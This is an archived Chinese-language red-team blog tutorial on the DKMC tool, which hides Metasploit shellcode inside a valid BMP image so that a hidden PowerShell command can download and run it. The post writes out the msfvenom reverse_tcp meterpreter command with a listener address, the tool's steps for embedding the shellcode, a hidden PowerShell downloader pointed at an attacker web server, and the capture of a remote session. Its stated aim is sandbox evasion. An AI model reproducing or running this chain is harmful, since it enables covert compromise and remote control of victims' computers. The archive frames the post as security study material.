---
title: DKMC | bmp | Msf | kali linux 2017
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/DKMC.html
published_at: '2017-09-24'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- ATT&CK
- linux
- Metasploit
summary: 视频演示： 和往常一样打开一些国外网站，吸收他们的知识，但是有个视频确是深深的吸引了我的眼球，也是一个不错的项目和思路，今天我就给我分享一下这款工具的使用。 GitHub： https://github.com/Mr-Un1k0d3r/DKMCyoutube：https://youtu.be/xGZ0X5eA2IA
  1...
license: 版权归原作者所有
content_hash: sha256:918cd0d6514957955312b35de62c2e306852dd8a8e81789eb3b34f7cbde7c399
---

> **原文标题**：DKMC | bmp | Msf | kali linux 2017
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/DKMC.html>
> **发布日期**：2017-09-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

和往常一样打开一些国外网站，吸收他们的知识，但是有个视频确是深深的吸引了我的眼球，也是一个不错的项目和思路，今天我就给我分享一下这款工具的使用。

GitHub： <https://github.com/Mr-Un1k0d3r/DKMC>
youtube：<https://youtu.be/xGZ0X5eA2IA>

## 1.Don’t Kill My Cat (DKMC)

DKMC是一个工具，它产生存储在多边形图片内的模糊的shellcode。 该图片是100％有效的，还有100％有效的shellcode。 这个想法是避免沙盒分析，因为它是一个简单的“合法”图片。 现在，该工具依靠PowerShell来执行最终的shellcode有效负载。

基本流程（过程）
1.生成shellcode （msfvenom）
2.将msf的shellcode嵌入到图片内
3.PowerShell下载图片并执行图片作为shellcode
4.得到 shell

## 2.安装使用

```markdown
$ git clone https://github.com/Mr-Un1k0d3r/DKMC
$ cd DKMC
$ mkdir output
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506263324017.jpg)

## 3.使用前准备

1.将所有类型的图片都转换bmp格式,关于如何转换可自行百度在线转换地址。
我这里已经提前转换好了

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506263654535.jpg)

2.准备一枚由msfvenom 生成的PAYLOAD，使用为未初始化的格式

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506263825342.jpg)

```markdown
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.103 LPORt=4444 -f raw >demon
```

3.启动msfconsole （控制台），进行监听

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506264396655.jpg)

## 4.正式使用DKMC功能

首先进入它的使用界面

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506263324017.jpg)

首先来简单介绍一下

```
1.sc功能 是将msf生成的raw文件 转换位shellcode代码
2.gen 功能 是将其msf的shellcode注入到BMP 图片中
3.ps 功能将其BMP的图片转换为powershell代码
4.web 功能 将其开启web功能
```

## 1.我们首先要用到的是sc功能

（将其msf的shellcode注入到BMP 图片中）

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506265200817.jpg)

设置msfvenom 生成的文件路径，然后run 生成shellcode

```
(shellcode)>>> set source demon
    [+] source value is set.
(shellcode)>>> run
```

将其shellcode代码进行保存，或者保存到文本文档 ，一会需要用到。
我们使用exit 退出当前模块，回到主菜单界面

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506265496004.jpg)

## 2.gen 功能

（是将其msf的shellcode注入到BMP 图片中）

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506265578788.jpg)

这里需要设置两个地方一个是
1.转换后的bmp图片文件 2.设置shellcode

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506265769879.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506265917418.jpg)

之后run ，output中会生成一个新的bmp 是由msfpayload注入生成的，之后我们还是一样exit ，退回主界面。使用ps功能

## 3.ps功能

(功能将其BMP的图片转换为powershell代码)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266034961.jpg)

这里需要设置的是url 这块，格式 set url [http://ip地址](http://ip地址/) ：端口号 /x.bmp

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266228942.jpg)

```
(powershell)>>> set url http://192.168.1.103:8081/output-1506265715.bmp
    [+] url value is set.
(powershell)>>> run
    [+] Powershell script:
powershell.exe -nop -w hidden
```

复制powershell代码 到文本文档 （可将其编辑格式为bat 或者ps1 即可）（本文不编辑其他格式直接复制粘贴代码）

4.web功能
（开启web服务）

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266510548.jpg)

folder 我这里就不设置他 ，因为bmp 生成的默认地址就是这个，需要改动的是我之前设置了url端口为8081，所以我这里也需要设置的一样为8081

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266631077.jpg)

## 5.运行代码，得到会话

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266879696.jpg)

得到会话，（这里我直接复制粘贴代码，可以选择将其编辑为bat、ps1、exe等格式运行）

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1506266911876.jpg)
